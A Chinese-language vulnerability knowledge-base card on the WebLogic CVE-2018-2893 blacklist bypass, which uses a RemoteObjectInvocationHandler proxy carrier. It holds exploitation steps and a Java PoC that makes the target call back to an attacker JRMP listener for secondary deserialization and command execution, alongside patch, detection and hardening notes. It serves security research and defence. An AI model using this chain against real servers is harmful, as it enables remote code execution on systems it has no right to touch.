---
id: web-java-component-weblogic-unicastref-blacklist-remoteobjectinvocationhandler-writeexternal
title: WebLogic CVE-2018-2893：类名黑名单只拉黑 sun.rmi.server.UnicastRef 时，RemoteObjectInvocationHandler 代理载体仍绕过——RemoteObject.writeObject 以 writeUTF("UnicastRef")+writeExternal 内联 ref，resolveClass 只见 handler 描述符
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-remoteobjectinvocationhandler-unicastref-blacklist-bypass
tags:
- weblogic
- java
- deserialization
- t3
- jrmp
- rmi
- unicastref
- remoteobjectinvocationhandler
- blacklist-bypass
- writeexternal
- secondary-deserialization
- rce
cve:
- CVE-2018-2893
severity: critical
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1451
  verified_at: '2026-12-21T03:38:48+08:00'
  notes: 已对照原文与图 01-04 核对：resolveProxyClass 拒 Registry（图01）、JRMPClient1 直接 return UnicastRef（图02）、RemoteObject.writeObject 的 getRefClass→writeUTF("UnicastRef")+writeExternal 分支（图03）、WebLogic resolveClass 的 checkLegacyBlacklistIfNeeded(descriptor.getName())（图04）均与原文一致；2018-04 补丁黑名单加 sun.rmi.server.UnicastRef、2018-07 补丁包黑名单 java.rmi.activation/sun.rmi.server 与类黑名单 UnicastRemoteObject/RemoteObjectInvocationHandler 的代码片段与原文一致；原文未附本变体独立执行截图（置信度 medium 正确）。无版本号区间（仅补丁月份），affected_versions 留空正确；domain=web 等于 path 第一段；非 DoS、无『未打通』；无作者/提交者名或外链。dedup：与 CVE-2017-3248 卡（2017 补丁前=第1轮）、CVE-2018-2628 卡（resolveProxyClass 修法绕过）、CVE-2018-2893 StreamMessageImpl 卡（同补丁状态但靠包装类二跳）、CVE-2018-3245 卡（7 月补丁后换 RemoteObject 子类 Stub）对比，补丁状态/载体/机制差异成立，--force dedup_review 成立。另记：既有卡 web-java-rmi-remoteobject-subclass-unicastref-blacklist-bypass 第 50 行称 RemoteObjectInvocationHandler 载体流中含 sun.rmi.server.UnicastRef 类描述符，与本文图 03/04 不符（该卡自身前文也述 RemoteObject.writeObject 的 getUTF 机制），非本篇卡，未改，供后续复核。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-unicastref-blacklist-remoteobjectinvocationhandler-writeexternal/
draft: false
kb_aliases:
- CVE-2018-2893
- UnicastRef 类名黑名单绕过
- RemoteObjectInvocationHandler 载体
- RemoteObject.writeObject writeExternal
- writeUTF UnicastRef 类描述符隐藏
- resolveClass 只见 RemoteObjectInvocationHandler
- WebLogicFilterConfig 黑名单不完整
---

## 一句话结论

WebLogic 2018 年 4 月补丁（CVE-2018-2628 修复）只在 `WebLogicFilterConfig` 的类名黑名单里新增了 `sun.rmi.server.UnicastRef`，这只能拦住直接序列化裸 `UnicastRef` 的载荷；常规 JRMPClient 载体 `RemoteObjectInvocationHandler + 动态代理` 仍然可用，且代理接口只需换成一个非 Registry 的任意接口（原文示例 `java.rmi.activation.Activator`，并指出任意接口如 `java.util.Map` 都行）：因为 `RemoteObject.writeObject` 调用 `ref.getRefClass()` 把 `"UnicastRef"` 写成普通 UTF 字符串再 `writeExternal` 内联 ref 数据，序列化流中不存在 `sun.rmi.server.UnicastRef` 类描述符，`resolveClass` 拿到的类名只有 `java.rmi.server.RemoteObjectInvocationHandler`（不在黑名单）；读侧 `RemoteObject.readObject` 再按 UTF 字符串用 `Class.forName` 重建 `UnicastRef` 并 `readExternal`，照常触发 DGC 回连 JRMPListener 完成二次反序列化执行命令。

## 原理

- **补丁只在类描述符名上匹配**：2018 年 4 月补丁在 `weblogic.utils.io.oif.WebLogicFilterConfig` 把 `sun.rmi.server.UnicastRef` 加入 `DEFAULT_BLACKLIST_CLASSES`（同批还有 commons-collections functors、xsltc.trax、javassist 等包与 groovy closure 等类）。`weblogic.rjvm.InboundMsgAbbrev$ServerChannelInputStream.resolveClass` 对每个类描述符调用 `WebLogicObjectInputFilter.checkLegacyBlacklistIfNeeded(descriptor.getName())`，命中即抛 `InvalidClassException`。
- **裸 UnicastRef 会被拦**：如果载荷直接序列化 `new UnicastRef(new LiveRef(new ObjID(...), new TCPEndpoint(host, port), false))`（不带 Proxy/Handler），流里就有 `sun.rmi.server.UnicastRef` 类描述符，`descriptor.getName()` 正是黑名单名字，补丁生效。
- **RemoteObjectInvocationHandler 载体的序列化形态**：`RemoteObjectInvocationHandler` 继承 `java.rmi.server.RemoteObject`，而 `RemoteObject` 有私有 `writeObject(ObjectOutputStream)` 钩子：先 `this.ref.getRefClass(out)`；`UnicastRef.getRefClass` 返回常量字符串 `"UnicastRef"`，于是走 `out.writeUTF("UnicastRef")` + `this.ref.writeExternal(out)` 分支。`UnicastRef/LiveRef` 是 `Externalizable`，`ObjID`、`TCPEndpoint(host, port)` 等都按原始字段写出；整个流里只有 `java.rmi.server.RemoteObjectInvocationHandler` 与其父类 `java.rmi.server.RemoteObject` 的类描述符，`sun.rmi.server.UnicastRef` 类名只以普通 UTF 字符串存在、不是类描述符。
- **读侧重建不走 resolveClass（原文调试截图）**：`RemoteObject.readObject` 用 `readUTF()` 读回 `"UnicastRef"`，按 `Class.forName("sun.rmi.server." + refClassName)` 反射创建 ref 并 `ref.readExternal(in)`；原文在 WebLogic `resolveClass` 下断点看到 `descriptor.getName()` 为 `java.rmi.server.RemoteObjectInvocationHandler`，因而 4 月黑名单（只含 `sun.rmi.server.UnicastRef`）不命中，而反序列化过程中仍会调用 `UnicastRef.readExternal()`。
- **回连与二次反序列化**：`UnicastRef.readExternal → LiveRef.read → DGCClient.registerRefs → DGCImpl_Stub.dirty → StreamRemoteCall.executeCall`，目标向 `TCPEndpoint` 指向的攻击者 JRMPListener 发起 DGC/JRMP 调用；JRMPListener 在响应/异常路径写回内层 gadget 序列化对象，目标用 JDK 自己的 `ObjectInputStream.readObject()` 二次反序列化后执行命令。
- **代理接口为何可任意**：2017 年的补丁只在 `resolveProxyClass` 拒绝 `java.rmi.registry.Registry` 代理接口；原文指出这里对接口没有要求、不必是 RMI 接口，随便找一个接口（如 `java.util.Map`）即可。回连发生在 `RemoteObject.readObject` 内，与代理接口类型无关。
- **为什么成立**：黑名单是"按类描述符名枚举危险叶子类"，而 `RemoteObject` 家族把 ref 的类名降级成 Externalizable 数据里的 UTF 字符串（写侧 `getRefClass`/`writeUTF`/`writeExternal`，读侧 `Class.forName` + `readExternal`）；只封 `sun.rmi.server.UnicastRef` 对同一行为的其他序列化形态失明。原文认为官方发布 4 月补丁前并未验证，修复只对"直投 UnicastRef"的载荷有效，Payload 2/3 依旧能用。
- **后续关闭**：2018 年 7 月补丁（`p27919965_1036_Generic`，CVE-2018-2893）把 `java.rmi.activation.*`、`sun.rmi.server.*` 加进包黑名单，并把 `java.rmi.server.UnicastRemoteObject`、`java.rmi.server.RemoteObjectInvocationHandler` 加进类黑名单，本载体随之失效。

原文给出的 7 月补丁黑名单变化（`WebLogicFilterConfig`）：

```java
private static final String[] DEFAULT_BLACKLIST_PACKAGES = { "org.apache.commons.collections.functors", "com.sun.org.apache.xalan.internal.xsltc.trax", "javassist", "java.rmi.activation", "sun.rmi.server" };
private static final String[] DEFAULT_BLACKLIST_CLASSES = { "org.codehaus.groovy.runtime.ConvertedClosure", "org.codehaus.groovy.runtime.ConversionHandler", "org.codehaus.groovy.runtime.MethodClosure", "org.springframework.transaction.support.AbstractPlatformTransactionManager", "java.rmi.server.UnicastRemoteObject", "java.rmi.server.RemoteObjectInvocationHandler" };
```

## 触发条件

- T3/T3S 端口可达且协议未被禁用（原文前置条件 1）。
- 目标已装 2017 年 `resolveProxyClass` 补丁（拒绝 `java.rmi.registry.Registry` 代理接口，`p24667634_1036_Generic`），因此代理接口不能再用 Registry，需换成其它任意接口。
- 目标已装 2018 年 4 月补丁（`WebLogicFilterConfig` 类黑名单含 `sun.rmi.server.UnicastRef`，`p27395085_1036_Generic`），但**未装** 2018 年 7 月补丁（`p27919965_1036_Generic`：`java.rmi.activation.*`、`sun.rmi.server.*` 包黑名单 + `RemoteObjectInvocationHandler`/`UnicastRemoteObject` 类黑名单）。
- 目标能出站访问攻击者 JRMPListener 端口（原文前置条件 2）。
- 目标 classpath 有可用的内层 gadget；原文配合 Jdk7u21 执行命令，要求低版本 JDK（原文前置条件 3）。
- 未启用覆盖 `java.rmi.server.*`/`sun.rmi.*` 的 JEP 290 全局过滤器。
- 仅限授权测试。

## 利用步骤

1. 攻击侧启动 JRMP 服务端（ysoserial `JRMPListener` 或自写 JRMP listener），内层 gadget 按目标依赖选择（原文用 Jdk7u21）。
2. 改写 ysoserial `payloads.JRMPClient.getObject`：保持 `UnicastRef + RemoteObjectInvocationHandler`，只把动态代理接口从 `java.rmi.registry.Registry` 换成任意其它接口（如 `java.rmi.activation.Activator` 或 `java.util.Map`），以避开 2017 年补丁的 `resolveProxyClass` 检查。
3. 重新编译打包，按 CVE-2017-3248 的 T3 投递步骤（T3 握手 + 发送序列化对象）发送。
4. 目标反序列化 `RemoteObjectInvocationHandler` → `RemoteObject.readObject` 重建 `UnicastRef` → DGC 回连 JRMPListener → 内层 gadget 二次反序列化执行；用文件副作用或外带通道确认命令执行。

## PoC

```java
// 改写 ysoserial payloads.JRMPClient 的核心：接口不限于 Registry，任意接口均可
ObjID id = new ObjID(new Random().nextInt());
TCPEndpoint te = new TCPEndpoint(attackerHost, 9999);
UnicastRef ref = new UnicastRef(new LiveRef(id, te, false));
RemoteObjectInvocationHandler handler = new RemoteObjectInvocationHandler(ref);
Object payload = Proxy.newProxyInstance(
        JRMPClient.class.getClassLoader(),
        new Class[]{ java.rmi.activation.Activator.class },   // 或 java.util.Map.class 等任意接口
        handler);
// return payload; 之后序列化并按 T3 协议投递。
// 序列化流中只有 java.rmi.server.RemoteObjectInvocationHandler / java.rmi.server.RemoteObject
// 类描述符，"UnicastRef" 仅以 UTF 字符串出现，不含 sun.rmi.server.UnicastRef 类描述符。
```

原文给出该绕过的思路、`RemoteObject.writeObject` 源码截图与 `resolveClass` 调试截图（`descriptor.getName()` 为 `java.rmi.server.RemoteObjectInvocationHandler`），但未附本变体独立的命令执行截图，置信度 medium。

## 变体与关联

- 关联：[[web-java-component-weblogic-cve-2017-3248-jrmpclient-deserialization]]（JRMPClient + JRMPListener 二次反序列化基础手法）、[[web-java-component-weblogic-cve-2018-2628-resolveproxyclass-bypass]]（上一轮：resolveProxyClass 只拦 Registry 接口，直投裸 UnicastRef 或换接口代理，其补丁边界注明 4 月补丁后的情形）、[[web-java-component-weblogic-cve-2018-2893-streammessageimpl-jrmpclient]]（同一补丁状态下的另一条绕过：用 StreamMessageImpl 包裹 JRMPClient，靠内层 ObjectInputStream 绕开外层黑名单，不需要换接口）、[[web-java-component-weblogic-cve-2018-3245-remoteobject-subclass-jrmp]]（7 月补丁后改用 RemoteObject 其它子类 Stub 承载 UnicastRef）、[[web-java-rmi-remoteobject-subclass-unicastref-blacklist-bypass]]（通用 Java 场景下同一 writeUTF+writeExternal 机制配 RemoteObject 子类 Stub 载体）。
- 变体：代理接口可换任意不在黑名单的接口（原文举例 `java.util.Map`）；内层 gadget 可换 CC/Jackson/TemplatesImpl 等（原文用 Jdk7u21）；JRMPListener 可换自定义 JRMP 服务端。
- 边界：7 月补丁把 `RemoteObjectInvocationHandler` 及 `java.rmi.activation.*`、`sun.rmi.server.*` 拉黑后本载体失效，攻击面转向 RemoteObject 其它子类（见 CVE-2018-3245 卡）；JEP 290 全局过滤器、禁止出站、关闭 T3/T3S 均可使该链失效。

## 检测与防御

- **修复**：安装 2018 年 7 月补丁 `p27919965_1036_Generic`（包黑名单 `java.rmi.activation.*`、`sun.rmi.server.*`；类黑名单 `java.rmi.server.RemoteObjectInvocationHandler`、`java.rmi.server.UnicastRemoteObject`），随后把父类 `java.rmi.server.RemoteObject` 整体纳入过滤。
- **黑名单设计**：不要按叶子类名枚举——`RemoteObject` 家族的 `writeObject`/`getRefClass` 会把 ref 类名降级为 UTF 字符串 + `writeExternal`，类描述符层面看不到 `UnicastRef`；应按父类/包（`java.rmi.server.*`、`sun.rmi.*`）或用 JEP 290 `ObjectInputFilter` 白名单过滤。
- **加固**：不需要时关闭 T3/T3S 协议；限制 WebLogic 出站到非业务端口（JRMP/DGC 回连直接失败）；启用 JEP 290 全局过滤器并覆盖内部创建的 ObjectInputStream。
- **检测**：T3 流中出现 `java.rmi.server.RemoteObjectInvocationHandler` / `java.rmi.server.RemoteObject` 类描述符并伴随明文字符串 `UnicastRef`、而无 `sun.rmi.server.UnicastRef` 类描述符；动态代理接口不是 `java.rmi.registry.Registry` 而是其它接口（如 Activator/Map）；目标向外部未知端口发起 DGC/JRMP 连接；`StreamRemoteCall.executeCall` 栈中出现二次 `readObject`。
